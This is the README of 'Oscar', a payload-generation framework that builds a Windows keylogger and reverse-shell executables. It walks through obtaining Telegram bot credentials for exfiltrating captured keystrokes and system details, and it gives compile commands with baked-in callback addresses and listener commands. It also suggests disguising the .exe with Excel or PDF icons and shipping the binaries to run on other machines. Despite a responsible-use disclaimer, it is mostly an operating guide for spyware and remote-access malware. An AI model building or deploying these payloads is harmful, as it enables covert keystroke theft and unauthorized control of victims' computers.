<p align="center">
  <img src="/images/Oscar_%20Dark%20Eclipse%20Techscape.png" width="850" alt="Oscar project banner" />
</p>

<h1 align="center">OSCAR</h1>

<p align="center">
  <strong>A Modular Payload Generation Framework</strong>
  <br />
  <sub>A Python CLI that orchestrates native Windows components written in C, C++ and Assembly.</sub>
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Status-In_Development-orange?style=flat-square" alt="Status: In Development" />
  <img src="https://img.shields.io/badge/Platform-Windows-blue?style=flat-square" alt="Platform: Windows" />
  <img src="https://img.shields.io/badge/Languages-Python%20%7C%20C%20%7C%20C%2B%2B%20%7C%20Assembly-lightgrey?style=flat-square" alt="Languages: Python, C, C++, Assembly" />
  <img src="https://img.shields.io/badge/License-MIT-green?style=flat-square" alt="License: MIT" />
</p>

<p align="center">
  <em>“There's chaos in you.”</em>
</p>

---

## Table of Contents

- [Table of Contents](#table-of-contents)
- [What Is Oscar?](#what-is-oscar)
- [What Does It Do?](#what-does-it-do)
- [Repository Structure](#repository-structure)
- [Prerequisites](#prerequisites)
- [Installation](#installation)
- [Quick Start](#quick-start)
- [Usage: Windows Keylogger](#usage-windows-keylogger)
  - [1. Create a Telegram bot and get your IDs](#1-create-a-telegram-bot-and-get-your-ids)
  - [2. Build](#2-build)
  - [3. What the payload does at runtime](#3-what-the-payload-does-at-runtime)
- [Usage: Windows Reverse Shell](#usage-windows-reverse-shell)
  - [1. Start a listener (attacker side)](#1-start-a-listener-attacker-side)
  - [2. Build the client](#2-build-the-client)
  - [3. What the payload does at runtime](#3-what-the-payload-does-at-runtime-1)
- [Listeners](#listeners)
- [Manual Builds](#manual-builds)
- [How the Builder Works](#how-the-builder-works)
- [Troubleshooting](#troubleshooting)
- [Security Notes](#security-notes)
- [Known Limitations](#known-limitations)
- [Development Roadmap](#development-roadmap)
  - [Done in the current tree](#done-in-the-current-tree)
  - [Remaining](#remaining)
- [Contributing](#contributing)
- [Responsible Use](#responsible-use)
- [About the Name](#about-the-name)

---

## What Is Oscar?

**Oscar is a Windows-focused payload generation project that uses a Python command-line interface to coordinate native components written in C, C++, and Assembly.**

The project started in 2022 as an experiment in simplifying the process of configuring and building native Windows executables. Rather than treating every implementation as a separate tool, Oscar explores how a common interface can organize components and provide a consistent workflow: you answer a few prompts, and the builder renders the source, compiles it with the native toolchain, and places the result in `dist/`.

The original prototype centers on a Windows keylogging component with local logging and Telegram reporting. The repository also contains reverse-shell clients (C and C++), a Python and a Ruby listener, and an Assembly keylogger implementation.

Oscar is intended for educational experimentation, controlled malware analysis, and authorized security research — see [Responsible Use](#responsible-use).

## What Does It Do?

| Component | Language | Status |
| --- | --- | --- |
| Command-line interface (`Oscar.py`) | Python | Working; 5-option menu |
| Payload builder (`modules/gnt.py`) | Python | Working; real path resolution, input validation, build verification |
| Keylogger | C++ | Working; Telegram reporting, local logs, hidden console, optional icon |
| Keylogger | C | Source present; build manually (uses GCC case-range syntax) |
| Keylogger | Assembly (MASM x86) | Completed source; needs MASM32, unverified at runtime |
| Reverse shell client | C++ | Working; Winsock connect-back with `cmd.exe` over the socket |
| Reverse shell client | C | Working; compiles on both Windows and Linux |
| Reverse-shell listeners | Python / Ruby | Working; single-client interactive session |
| Linux payloads | — | Not implemented (menu placeholder) |
| macOS payloads | — | Not implemented (`Payloads/mac-os/todo`) |
| Automated tests / CI | — | Not established |

## Repository Structure

```text
Oscar/
├── Oscar.py                       # CLI entry point (menu)
├── modules/
│   ├── banner.py                  # banner + menu rendering
│   └── gnt.py                     # payload builders (keylogger, reverse shell)
├── Payloads/
│   ├── listeners/
│   │   ├── listener.py            # reverse-shell listener (Python)
│   │   └── listener.rb            # reverse-shell listener (Ruby)
│   ├── mac-os/
│   │   └── todo
│   └── windows/
│       ├── keylogger/
│       │   ├── C/keylog.c
│       │   ├── C++/keylog.cpp     # used by the builder
│       │   └── Assembly/keylog.asm
│       └── reverse_shell/
│           ├── C/shell.c
│           └── C++/shell.cpp      # used by the builder
├── icon/                          # icons selectable during the build
├── build/                         # generated temp sources (gitignored)
├── dist/                          # compiled payloads (gitignored)
├── log.log                        # last compiler output (gitignored)
├── requirements.txt
├── LICENSE
└── README.md
```

## Prerequisites

| Requirement | Why | Notes |
| --- | --- | --- |
| Python 3.8+ | Runs the CLI | Only dependency is `colorama` |
| MinGW-w64 (`g++`, `windres`) | Compiles the C/C++ payloads and icons | [MSYS2](https://www.msys2.org) or [WinLibs](https://winlibs.com) builds both work |
| libcurl (development files) | Telegram HTTPS reporting in the keyloggers | MSYS2: `pacman -S mingw-w64-ucrt-x86_64-curl` |
| MASM32 SDK | Only for the Assembly keylogger | Not needed for menu options 1 and 2 |
| Ruby (optional) | Only for the Ruby listener | The Python listener covers the same need |

## Installation

```bash
# 1. Clone
git clone https://github.com/Arash-abraham/Oscar.git
cd Oscar

# 2. Install the Python dependency
python -m pip install -r requirements.txt        # just colorama

# 3. Install a native toolchain (skip if you already have MinGW-w64)
```

**Toolchain on Windows (pick one):**

- **MSYS2 (recommended):** install from <https://www.msys2.org>, then in the *UCRT64* shell:
  ```bash
  pacman -S mingw-w64-ucrt-x86_64-gcc mingw-w64-ucrt-x86_64-curl
  ```
- **WinLibs:** download a compiler build *with* libcurl from <https://winlibs.com> and add its `bin` directory to your `PATH`.

**Verify** (in a normal terminal, not the MSYS2 shell if using WinLibs):

```bash
g++ --version
windres --version
```

If both print a version, menu options 1 and 2 will work.

> **Linux/macOS:** the CLI runs anywhere Python runs, but it builds Windows binaries, so you need a MinGW cross-compiler (`x86_64-w64-mingw32-g++`) and currently must invoke it through the manual commands in [Manual Builds](#manual-builds). The menu itself only drives the native Windows toolchain.

## Quick Start

```bash
python Oscar.py
```

```
 [1] Windows keylogger        [2] Windows reverse shell
 [3] Linux keylogger (soon)   [4] Help & Developer
 [5] Exit . . .
```

| Option | What happens |
| --- | --- |
| `1` | Builds a Telegram-reporting keylogger `.exe` (see below) |
| `2` | Builds a reverse-shell `.exe` that calls back to your listener |
| `3` | Placeholder — Linux is not implemented yet |
| `4` | Help, developer links, listener usage reminder |
| `5` | Exit (Ctrl+C also exits cleanly) |

## Usage: Windows Keylogger

### 1. Create a Telegram bot and get your IDs

1. Message [@BotFather](https://t.me/BotFather) on Telegram → `/newbot` → follow the prompts → you receive a **bot token** (looks like `123456789:AAE...`).
2. Send any message to your new bot (bots cannot message you first).
3. Open `https://api.telegram.org/bot<TOKEN>/getUpdates` in a browser and find `"chat":{"id":...}` — that number is your **chat ID** (channel IDs start with `-100`).

### 2. Build

Run `python Oscar.py` → option `1`:

| Prompt | Meaning |
| --- | --- |
| Name | Output file name → `dist/<name>.exe` (letters, digits, `_`, `-`, `.` only) |
| Bot Token | The token from BotFather |
| User Info | The numeric chat ID |
| Icon Number | 1–9, e.g. Excel, PDF, VLC … the icon is compiled into the `.exe` |

The builder compiles for a moment and then reports success or failure with the compiler output. Artifacts:

- `dist/<name>.exe` — the payload
- `build/` — temporary rendered source and icon object (safe to delete)
- `log.log` — full compiler output from the last build

### 3. What the payload does at runtime

When the `.exe` runs it will:

1. Create a `logs/` directory in its working directory and open a timestamped log file.
2. Send a startup message to your Telegram bot containing the username, computer name, OS version and CPU core count.
3. Hide its console window and start recording keystrokes.
4. Append every keystroke to the local log file **and** send the buffer to Telegram after every 50 keys (or on Enter).

Run it with runtime credentials instead of compiled-in ones:

```bash
keylogger.exe <BOT_TOKEN> <CHAT_ID>
```

> **Note on distribution:** the payload links libcurl dynamically. To run it on a machine without MinGW installed, either ship the required curl DLLs next to it or rebuild with `-static` (see [Manual Builds](#manual-builds)).

## Usage: Windows Reverse Shell

### 1. Start a listener (attacker side)

```bash
python Payloads/listeners/listener.py 0.0.0.0 4444
```

### 2. Build the client

Run `python Oscar.py` → option `2`:

| Prompt | Meaning |
| --- | --- |
| Name | Output file name → `dist/<name>.exe` |
| LHOST | The IP the client should connect back to (your IP) |
| LPORT | The port your listener is on (1–65535, e.g. 4444) |

The address and port are **baked in at compile time** (like `LHOST`/`LPORT` in msfvenom), so the `.exe` needs no arguments. It is also linked `-static`, so it runs without MinGW runtime DLLs. It can still be overridden at runtime: `shell.exe <IP> <PORT>`.

### 3. What the payload does at runtime

1. Resolves the address (dotted IP or hostname) and connects to your listener over TCP.
2. Spawns `cmd.exe` with its **stdin/stdout/stderr attached directly to the socket**.
3. You now have an interactive shell in the listener. Type `exit` in the listener to end the session.

Works on the same LAN out of the box; over the internet you need port-forwarding or a reachable host, and the target firewall may prompt.

## Listeners

Two interchangeable listeners ship in `Payloads/listeners/`:

```bash
# Python (default)
python Payloads/listeners/listener.py 0.0.0.0 4444
python Payloads/listeners/listener.py --default          # 0.0.0.0:4444

# Ruby
ruby Payloads/listeners/listener.rb 0.0.0.0 4444
ruby Payloads/listeners/listener.rb --default
```

Features: single-client interactive session, `exit`/`quit` to close, `clear` to reset the screen, Ctrl+C to disconnect, automatic cleanup of sockets. Both accept one connection; there is no reconnection handling (see [Known Limitations](#known-limitations)).

## Manual Builds

The menu covers the common path. To build each component by hand:

| Component | Command |
| --- | --- |
| Keylogger (C++) | `g++ -O2 -o keylogger.exe Payloads/windows/keylogger/C++/keylog.cpp -mwindows -lcurl` |
| Keylogger (C++) — portable | add `-static` (needs a static libcurl) |
| Keylogger (C) | `gcc -O2 -o keylogger.exe Payloads/windows/keylogger/C/keylog.c -mwindows -lcurl` |
| Reverse shell (C++) | `g++ -O2 -static -o shell.exe Payloads/windows/reverse_shell/C++/shell.cpp -lws2_32 -mwindows` |
| Reverse shell (C++, defaults baked in) | add `-DDEFAULT_LHOST="192.168.1.5" -DDEFAULT_LPORT=4444` |
| Reverse shell (C, Windows) | `gcc -O2 -o shell.exe Payloads/windows/reverse_shell/C/shell.c -lws2_32 -mwindows` |
| Reverse shell (C, Linux) | `gcc -O2 -o shell Payloads/windows/reverse_shell/C/shell.c` |
| Cross-compile from Linux | `x86_64-w64-mingw32-gcc -O2 -o shell.exe .../shell.c -lws2_32 -mwindows` |
| Keylogger (Assembly) | see below |

**Keylogger credentials for manual builds:** either replace `YOUR_TELEGRAM_BOT_TOKEN` / `YOUR_CHAT_ID` in the source, or pass them as arguments: `./keylogger.exe <TOKEN> <CHAT_ID>`.

**Assembly keylogger (MASM32):**

```bash
:: 1. Edit szBotToken / szChatID in the .data section of the file first
cd Payloads\windows\keylogger\Assembly
\masm32\bin\ml /c /coff keylog.asm
\masm32\bin\link /SUBSYSTEM:CONSOLE keylog.obj
```

It uses WinInet for real HTTPS (TLS) Telegram delivery, writes the same `logs\keylog_<timestamp>.log` files, and needs no arguments.

**Notes:**

- The C keylogger uses a GCC extension (`case 0x30 ... 0x39`) — build it with MinGW, not MSVC.
- The C reverse shell compiles unchanged on Linux (`/bin/sh` backend) and Windows (`cmd.exe` backend).

## How the Builder Works

When you pick a menu option, `modules/gnt.py`:

1. Checks that the required toolchain (`g++`, optionally `windres`) exists on your `PATH`.
2. Validates every input (file-name characters, numeric chat ID, port range, …).
3. Renders the payload source: reads the template from `Payloads/`, replaces the placeholders, writes it to `build/`.
4. Compiles the icon you chose with `windres` into a `.o`; if `windres` or the icon is missing the build **continues without the icon** and tells you so.
5. Runs the compiler as an argument list (no `shell=True`), captures all output into `log.log`.
6. **Verifies the result**: compiler exit code *and* the existence of `dist/<name>.exe`. On failure it prints the last lines of the compiler output; nothing is silently “assumed to work”.

`build/`, `dist/` and `log.log` are generated files and are gitignored.

## Troubleshooting

| Symptom | Cause / fix |
| --- | --- |
| `Required tools not found on PATH: g++` | Install MinGW-w64 (see [Installation](#installation)) and reopen the terminal |
| `Build FAILED` + `cannot find -lcurl` | libcurl development files missing — MSYS2: `pacman -S mingw-w64-ucrt-x86_64-curl`, or use a WinLibs build that bundles curl |
| Icon skipped message | `windres` not found or icon file missing — the `.exe` still builds, just without a custom icon |
| Keylogger certificate errors at runtime | Your libcurl validates against a CA file: place a `cacert.pem` next to the `.exe` (curl builds using the Windows certificate store/schannel don’t need this) |
| `.exe` runs on the build machine but not elsewhere | Dynamic libcurl/MinGW DLLs — rebuild with `-static` or ship the DLLs |
| Reverse shell connects, then nothing | A firewall or AV on the target side is interfering; also confirm the listener is listening before running the client |
| `The chat id must be numeric` | Personal chats are plain numbers; channels/groups include a leading `-` (e.g. `-1001234…`) |
| `mklink`/`clear` misbehaves in listener | Type `clear` in the listener prompt to reset the screen |
| Old behavior: “payload generated” but no file | That was the pre-rewrite builder guessing after fixed `sleep()`s — it now actually verifies; check `log.log` |

## Security Notes

- **TLS verification is enabled** in the C/C++ keyloggers (`CURLOPT_SSL_VERIFYPEER/HOST = 1`) and the Assembly version uses WinInet over HTTPS with default certificate validation. Earlier revisions disabled verification; that was a bug, not a feature.
- The keylogger sends **username, computer name, OS version, core count and captured keystrokes** to the Telegram bot you configure, and stores keystrokes in a local `logs/` directory. Nothing else is collected; no persistence, no propagation.
- Expect **antivirus products to detect a compiled keylogger**. That is expected for a binary with this behavior, and Oscar deliberately does **not** include AV-evasion techniques. Rebuilding changes the hash, not the classification.
- The reverse shell is a plain unencrypted TCP session. Traffic between client and listener is not confidential — fine for a lab, not for anything sensitive.

## Known Limitations

- Windows-only payload generation through the menu; Linux and macOS are placeholders.
- The listeners handle **one** client, with no session reconnection, multi-session or TLS.
- The Assembly keylogger is **AI-generated source that has not been executed end-to-end** in this repository — it assembles with MASM32, but treat it as unverified.
- The C keylogger is not wired into the menu (builder uses the C++ implementation); build it manually.
- No automated tests and no CI yet.
- Telegram reporting has no retry/backoff; if a send fails the batch is dropped (it remains in the local log file).

## Development Roadmap

### Done in the current tree

- [x] Builder pointed at the real `Payloads/` tree (the stale `CPP-Payload/` references are gone)
- [x] Build verification: compiler exit code + output file existence, with visible errors
- [x] Input validation for all builder prompts
- [x] Icon compiled through `windres` (graceful fallback)
- [x] Reverse-shell builder wired into the menu with compile-time LHOST/LPORT
- [x] C++ reverse-shell client implemented (was an empty TODO file)
- [x] Windows branch implemented in the C reverse shell
- [x] Assembly keylogger TODO sections implemented (Telegram via WinInet, logging, naming)
- [x] TLS certificate verification restored
- [x] Dependency list cleaned up (`requirements.txt` = `colorama`)
- [x] `.gitignore` and MIT `LICENSE` added; build artifacts untracked

### Remaining

- [ ] Linux keylogger/payload support (menu option 3)
- [ ] macOS support (`Payloads/mac-os/todo`)
- [ ] Wire the C keylogger and the Assembly keylogger into the builder
- [ ] Listener: reconnection, multiple sessions, optional TLS
- [ ] Automated tests + CI
- [ ] Configuration format and component registry (plugin architecture)
- [ ] Public-IP reporting in the startup message (currently a code TODO)

## Contributing

Contributions are welcome, particularly in the areas of code quality, testing, dependency management and architecture.

When submitting a bug report, include:

- Your operating system and Python version
- The affected file or component
- The steps required to reproduce the issue
- Relevant error output (the tail of `log.log` for build problems)
- Expected behavior versus actual behavior

Please avoid including real credentials, bot tokens, private logs, or other sensitive information in public issues.

## Responsible Use

Oscar is intended for **educational experimentation, controlled malware analysis, and authorized security research**.

Some components capture keyboard input, collect system information, and transmit data to a configured Telegram destination, or provide remote command execution. These behaviors are sensitive and must be clearly understood before any testing.

- Only run these tools on systems **you own or have explicit written authorization** to test.
- Do not use Oscar for covert monitoring, unauthorized data collection, or access to systems belonging to others.
- Check the laws that apply in your jurisdiction before building or distributing binaries with these behaviors.

The maintainers are not responsible for misuse.

## About the Name

Oscar was inspired by Oscar Isaac and the period when development began in 2022. The name stayed with the project as it evolved.

---

<p align="center">
  <sub>Built for learning, experimentation, and responsible security research.</sub>
</p>